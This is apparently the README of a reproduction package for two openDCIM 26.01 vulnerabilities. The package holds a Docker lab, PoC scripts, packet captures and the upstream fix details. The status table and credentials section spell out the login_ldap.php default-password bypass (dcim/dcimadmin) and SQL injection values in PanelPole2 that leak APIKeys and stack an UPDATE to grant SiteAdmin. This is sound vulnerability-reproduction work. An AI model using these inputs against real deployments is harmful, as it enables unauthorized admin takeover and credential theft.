# openDCIM 26.01 —— 复现镜像 + CVE-2026-162566 / CVE-2026-159162 复现交付

本目录是交付根目录：一个 openDCIM **26.01**（受影响范围 20.01 before 26.02）复现镜像
（`role=repro`，容器内 80/tcp，Apache + PHP 8.2 + 内置 MariaDB，`AUTHENTICATION=OIDC`），
以及两条漏洞的 PoC、抓包证据与复现报告：

- 种子 **CVE-2026-162566**：`login_ldap.php` 在 SAML/OIDC 安装上仍可访问并接受默认应急凭据
  `LDAP_Debug_Password`=`dcimadmin`，未认证 POST `username=dcim&password=dcimadmin` 即获 SiteAdmin 会话。
- 扩展候选 **CVE-2026-159162**（由种子 NVD/CVE.org 关键词 `opendcim` 检索得到，`discovered_from`）：
  `PowerDistribution::UpdatePDU()` 的 `PanelPole2` 未加引号 SQL 注入，已认证写权限用户经
  `devices.php` 保存 CDU 可读库（APIKey）并用堆叠 UPDATE 把自己/他人提为 SiteAdmin
  （前置条件：已认证且 WriteAccess 的会话；本 OIDC lab 用 `login_ldap.php` 应急登录取得该会话）。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、slimming）
- 漏洞报告：`REPORT-CVE-2026-162566.md`、`REPORT-CVE-2026-159162.md`
- PoC：`poc/cve-2026-162566.py`、`poc/cve-2026-159162.py`
- 证据：`evidence/CVE-2026-162566.pcap`、`evidence/CVE-2026-159162.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选检索记录：`docs/CVE-2026-162566-nvd-candidates.md`（`channel=api+cveorg`，样本 6 / 选中 1 / 复现 PASS）

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162566 | PASS | 97 | evidence/CVE-2026-162566.pcap | poc/cve-2026-162566.py | REPORT-CVE-2026-162566.md | openDCIM 26.01 with AUTHENTICATION=OIDC: anonymous GET /configuration.php -> 302 login_oidc.php; POST /login_ldap.php dcim/wrong-password -> 200 'Login failed' and session stays 302; POST /login_ldap.php username=dcim&password=dcimadmin (default LDAP_Debug_Password) -> 302 /index.php + PHPSESSID; replay GET /configuration.php -> 200 (SiteAdmin form, Emergency Bypass Password) and GET /usermgr.php -> 200 |
| CVE-2026-159162 | PASS | 207 | evidence/CVE-2026-159162.pcap | poc/cve-2026-159162.py | REPORT-CVE-2026-159162.md | openDCIM 26.01 (AUTHENTICATION=OIDC): anonymous devices.php 302 -> login_oidc.php; with a write-access session, CDU edited through devices.php: PanelPole2=(SELECT LEFT/RIGHT(APIKey,20/12) FROM fac_People WHERE PersonID=..) leaked the target's server-generated 32-hex APIKey into the page, and PanelPole2='0;UPDATE fac_People SET SiteAdmin=1 WHERE PersonID=..;UPDATE ...' promoted the low-privilege write user to SiteAdmin=1 (verified on usermgr.php); benign PanelPole2=7 changed nothing |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 交付镜像 tag：`opendcim:26.01`；digest：
  `sha256:0be8173c4d05cf287fad6324e890b638beeee6d4299ff2e130ea6f17da308f1b`
- 交付 tar：放在交付目录之外的外部 tar 目录（本轮：`/home/wsl/chat/docker_tar/opendcim_26.01_w007.tar`），
  `tar_bytes=615225344`，`tar_sha256=fa3adbe142c86459ca3844fd8b4d1d58f05a432332eb0e79b0a879528e5f24cb`
  （以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准；交付目录内不含 tar）
- 导入与校验（无需伴生 `.tar.sha256`）：

```bash
# 在外部 tar 目录中按 sha256 + 字节数找到匹配的 tar
sha256sum <外部 tar 目录>/*.tar
#   -> fa3adbe142c86459ca3844fd8b4d1d58f05a432332eb0e79b0a879528e5f24cb（bytes=615225344）
docker load -i <匹配的 tar 文件>
docker image inspect --format '{{.Id}}' opendcim:26.01
#   -> sha256:0be8173c4d05cf287fad6324e890b638beeee6d4299ff2e130ea6f17da308f1b
```

- 内容：Debian 12 bookworm-slim + apache2 + libapache2-mod-php8.2（`pdo_mysql` 等扩展）
  + mariadb-server 10.11 + 上游 `opendcim/openDCIM` tag **26.01** 源码（`vendor/` 随上游 tar 自带）。
  镜像自带数据库：容器首启时在容器内初始化 MariaDB（`/var/lib/mysql`）并导入 schema。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：`profile=repro-rebuild`，
  `before_bytes=1144630005` → `after_bytes=605589297`（约 -47%），
  methods：`rebase-debian-bookworm-slim-distro-php82`、`drop-php-build-toolchain-layer`、
  `apt-no-install-recommends-same-layer-clean`、`delete-preinitialized-mysql-datadir`；
  `verified_digest` 与镜像 digest 一致。瘦身后的最终镜像已重新跑 PoC / PCAP / `repro-verify` 验证（PASS）。

## 启动

建议只绑 127.0.0.1（容器无特权，不需要 `--privileged` / `--network host` / `--cap-add`）：

```bash
docker run -d --name opendcim-26 -p 127.0.0.1:18260:80 opendcim:26.01
docker port opendcim-26          # 如果用了 -P，每次重建端口都会变，必须现查
# 首次启动约 12–16 秒完成 MariaDB 初始化 + create.sql + 升级 SQL + 初始管理员创建
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{redirect_url}\n' http://127.0.0.1:18260/
#   -> 302 http://127.0.0.1/login_oidc.php
```

使用 `-P` 时（每次重新分配宿主机端口，需 `docker port` 现查）：

```bash
docker run -d -P --name opendcim-26 opendcim:26.01
docker port opendcim-26 80/tcp
```

- 容器内只有一个对外端口：`80/tcp`（Apache；MariaDB 只听容器内 127.0.0.1:3306）。
- 数据库随容器落盘在 `/var/lib/mysql`，重建容器即回到干净初始状态（每次容器首启都会重新建库并种入默认配置）。
- 可用环境变量覆盖：`OPENDCIM_AUTH`（默认 `OIDC`；也支持 `Saml`/`LDAP`/`Apache`）、
  `OPENDCIM_DB_HOST/NAME/USER/PASS`、`OPENDCIM_ADMIN_USER`。

## 默认凭据（实验用，**弱口令**，严禁原样用于任何对外/不可信环境）

- 漏洞默认应急口令：`login_ldap.php` 的 `username=dcim` / `password=dcimadmin`
  （来自上游 `create.sql` 第 993 行 `LDAP_Debug_Password` 默认值）
- 应用初始 SiteAdmin：UserID `dcim`（LastName Administrator / FirstName Emergency，
  `SiteAdmin=1, WriteAccess=1, ReadAccess=1, ContactAdmin=1`），**无本地密码**（本镜像 `AUTHENTICATION=OIDC`）
- 数据库：库 `dcim`，用户 `dcim` / `dcim`（容器内 `mysql -uroot` 经 unix socket `/run/mysqld/mysqld.sock`）

## 一键验证

```bash
# 1) 未认证控制组：首页应被导向 OIDC 登录
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{redirect_url}\n' http://127.0.0.1:18260/
#    302 http://127.0.0.1/login_oidc.php

# 2) 跑 PoC（会自带对照 + 触发 + 重放，末行应为 REPRO_VERDICT: PASS）
python3 poc/cve-2026-162566.py --target http://127.0.0.1:18260

# 2b) 扩展候选 CVE-2026-159162（SQL 注入，前置需要已认证写权限会话）
python3 poc/cve-2026-159162.py --target http://127.0.0.1:18260

# 3) 手工抓包复验（详见 REPORT-CVE-2026-162566.md §4 / REPORT-CVE-2026-159162.md §4）
bash $KIT/scripts/capture-pcap.sh start t1 --port 18260 --iface any --max-secs 120
REPRO_NONCE=<STARTED 行里的 nonce> python3 poc/cve-2026-162566.py --target http://127.0.0.1:18260
sleep 3 && bash $KIT/scripts/capture-pcap.sh stop t1 --summary
```

## 已知现象

- 首次启动需 12–16 秒（MariaDB 初始化 + 导入 schema + 升级 SQL + 创建管理员），期间 HTTP 连接会被拒。
- 未登录跳转的 `Location` 头**不带端口**（`http://127.0.0.1/login_oidc.php`）：上游 `redirect()` 用
  `path()` 拼 `SERVER_NAME`，丢掉了 `Host` 里的端口。PoC 不跟随重定向、直接用绝对 URL；
  用浏览器手动点跳转时需补上映射端口。
- `configuration.php` 在 PHP 8.2 下会打印 `DateTime::__construct(): Passing null ... deprecated`
  警告文本（上游代码兼容问题），不影响页面与功能。
- 上游 `create.sql`（26.01 与 26.02 都有）在 `fac_MediaConnectors` 建表处有主键拼写错误
  `PRIMARY KEY (ConnectorIDid)`；入口脚本按 `install.php` 的容错语义用 `mysql --force` 执行 `create.sql`，
  再依次套用上游 `db-23.04-to-25.01.sql`、`db-25.01-to-26.01.sql`（后者把 `Version` 置为 `26.01`）修补 schema。
- 上游 `create.sql` 把 `fac_Config.Version` 写成 `23.03`；若手工走 `install.php` 网页流程需反复刷新升级页，
  本镜像入口脚本已自动完成，首次启动后 `Version=26.01`。
- 本机若全局设置了 `HTTP_PROXY/HTTPS_PROXY`，访问 `127.0.0.1` 请加 `--noproxy '*'`。

## 本环境不展示什么（边界）

- 只动态验证了 **openDCIM 26.01 + `AUTHENTICATION=OIDC`** 这一组合；**SAML** 模式只做了代码路径静态确认
  （同一 `$loginPage=true` 跳过分支，26.02 修复语句同时覆盖两者），**未动态测试**。
- **未**用 26.02 修复版做动态对照（仅源码 diff：26.02 在 `login_ldap.php` 顶部加入
  `if(AUTHENTICATION!="LDAP"){ http_response_code(404); exit; }`）。
- 未测试 `LDAP` 模式（该模式按设计同样接受这个应急口令，不属于本 CVE 的 SAML/OIDC 绕过表述）。
- 种子 CVE-2026-162566 的验证止于“获得 SiteAdmin 会话并可访问配置页/用户管理页/首页菜单”；
  “用该会话做写操作”只在候选 CVE-2026-159162 的 PoC 流程里用到（建 CDU、建用户），
  未测试保存系统配置等其它写操作。
- 候选 CVE-2026-159162 要求**已认证且 WriteAccess** 的会话：本 lab（OIDC 无 IdP）用
  `login_ldap.php` 应急口令取得该会话；未用“正常登录的非管理员写权限用户”做完整链路验证。
  未测试 26.02 修复版的动态对照（仅源码 diff：`PanelPole2` 加引号）。
- 不包含 20.01–23.04 各历史版本；镜像只复现 26.01。

## 参考

- 上游源码（tag 26.01）：`login_ldap.php`（第 78–97 行应急口令分支）、`create.sql`（第 993 行默认口令）、
  `misc.inc.php`（第 880 行起的 SAML/OIDC 跳转，`$loginPage` 置位时跳过）、
  `classes/PowerDistribution.class.php` 的 `UpdatePDU()`（`PanelPole2=$this->PanelPole2` 未加引号）
- 修复版本：26.02（`login_ldap.php` 顶部新增非 LDAP 模式 404 退出；`PanelPole2` 改为带引号）
- NVD：https://nvd.nist.gov/vuln/detail/CVE-2026-162566 、https://nvd.nist.gov/vuln/detail/CVE-2026-159162
